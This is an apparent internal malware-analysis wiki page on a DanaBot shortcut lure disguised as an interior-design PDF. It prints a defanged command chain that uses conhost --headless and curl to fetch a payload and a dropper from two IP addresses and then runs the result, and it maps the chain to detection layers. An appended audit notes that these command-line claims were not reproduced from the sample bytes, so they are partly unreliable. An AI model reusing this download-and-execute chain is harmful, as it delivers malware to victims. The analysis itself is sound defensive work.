---
title: "Windows 2026-03 DanaBot（首次入库银行/远控 MaaS）室内设计诱饵 Completed Interior Design.pdf.lnk（conhost --headless + 双 IP 拆分载荷实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "DanaBot-ConhostHeadless-LNK"
sha256: 5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e
first_seen: "2026-03-14"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\5fcb32e1f7ed6c04\\5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["windows_lnk_shortcut", "remote_payload_delivery"]
coercion_mechanisms: ["interior_design_pdf_lure"]
evasion_techniques: ["pdf_double_extension", "obfuscated_shortcut_arguments"]
solvable_layers: ["HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2026-03 DanaBot（首次入库银行/远控 MaaS）室内设计诱饵 Completed Interior Design.pdf.lnk（conhost --headless + 双 IP 拆分载荷实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e` |
| **归档 SHA-256（MalwareBazaar）** | `5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e` |
| **原始文件名 / 类型** | `Completed Interior Design.pdf.lnk` / `lnk`（`2,164` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `DanaBot-ConhostHeadless-LNK` |
| **首次捕获日期 / 情报标签** | `2026-03-14` / `DanaBot, lnk` |
| **本地解包实样路径** | [5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/5fcb32e1f7ed6c04/5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\5fcb32e1f7ed6c04\5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.lnk`) |
| **本地原始加密归档路径** | [5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.zip`) |
| **挂载父页面** | [[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]] |

## 2. 实样深度逆向摘要

2026-03-14 实时捕获的 **全库首例老牌模块式银行木马与 MaaS `DanaBot`** 双扩展名快捷方式 **`Completed Interior Design.pdf.lnk`**（2,164 字节）。样本采用前沿无窗口进程隐藏技巧——不直接指向 `cmd.exe`，而是通过系统终端宿主 **`%SystemRoot%\System32\conhost.exe --headless`** 静默无黑框拉起 `cmd.exe /c start "" /b curl.exe`，并特意将加密配置载荷与加载器拆放在**两个独立境外裸 IP**（`213[.]165[.]47[.]137:8080/payload -> %TEMP%\msupd.bin` 与 `213[.]165[.]45[.]163/dropper -> %TEMP%\msupd.exe`），全部落盘后再静默启动 `msupd.exe`！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `2,164` 字节
- **文件头魔数**：`0x4c000000`
- **提取网络指标（已去活）**：`hxxp://213[.]165[.]45[.]163/dropper, hxxp://213[.]165[.]47[.]137:8080/payload`
- `conhost --headless` + 双 IP 拆分投毒命令行铁证：`conhost[.]exe --headless cmd[.]exe /c start "" /b curl[.]exe -s -o %TEMP%\msupd[.]bin hxxp://213[.]165[.]47[.]137:8080/payload && curl[.]exe -s -o %TEMP%\msupd[.]exe hxxp://213[.]165[.]45[.]163/dropper && start "" /b %TEMP%\msupd[.]exe`。

## 4. 真实诱导与攻击链还原

以设计交付稿 `Completed Interior Design.pdf.lnk` 诱骗双击 -> 借 `conhost --headless` 全程无弹窗执行双 IP `curl.exe` 下载 -> 落地假更新 `msupd.exe`+`msupd.bin` -> 植入 `DanaBot` 实施浏览器注入与 VNC 远控。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.lnk` 调用 `conhost.exe --headless` 联动 `curl.exe` 向 `%TEMP%` 写入 `.exe` 100% 静态判黑；`HSDR` 阻断 `conhost.exe --headless` 派生公网裸 IP 下载并启动 `%TEMP%` 可执行文件。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 无可验证 SG：LNK 二进制未暴露命令行串，静态规则命中不可盲标。
- **落盘二进制精确校验**：`SHA-256 = 5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/5fcb32e1f7ed6c04/5fcb32e1f7ed6c0419b687398b2856cb1f5f7040c3eb7585d986119a6c85472e.lnk)

**实证复核摘要**：该 LNK 为 2164 字节二进制快捷方式，格式与哈希可核对，但本地提取未暴露命令行/URL 串，行为层结论依赖 MD 断言。静态边界为元数据加行为边界。

**本地磁盘实测证据锚点**：
- 文件 2164 字节，magic 4c00000001140200 为 Windows Shell Link 头，printable_ratio 0.179
- sha256_actual 与 MD 一致（5fcb32e1…），但本地未提取到 URL 或命令行明文

**自查纠偏记录（较旧版报告修正项）**：
- MD 将 SG 列为可解层，但本地提取 binary_string_count=2 且 interesting_strings 为空，命令行为串缺失
- MD 所述 conhost --headless、双 IP curl 与 PDF 双扩展名未在字节提取中复现，属待复核断言
<!-- CLAUDE_AUDIT_END -->
